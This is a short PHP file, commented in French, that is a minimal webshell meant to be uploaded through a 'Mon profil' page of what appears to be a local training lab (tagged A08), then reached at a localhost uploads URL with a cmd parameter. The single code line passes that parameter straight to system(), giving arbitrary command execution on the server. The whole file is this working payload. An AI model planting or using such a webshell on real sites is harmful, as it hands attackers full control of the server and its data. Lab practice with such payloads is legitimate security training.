<?php
// Webshell minimal à téléverser via la page "Mon profil" (A08).
// Une fois en ligne : http://localhost:8080/uploads/shell.php?cmd=id
system($_GET['cmd'] ?? 'id');
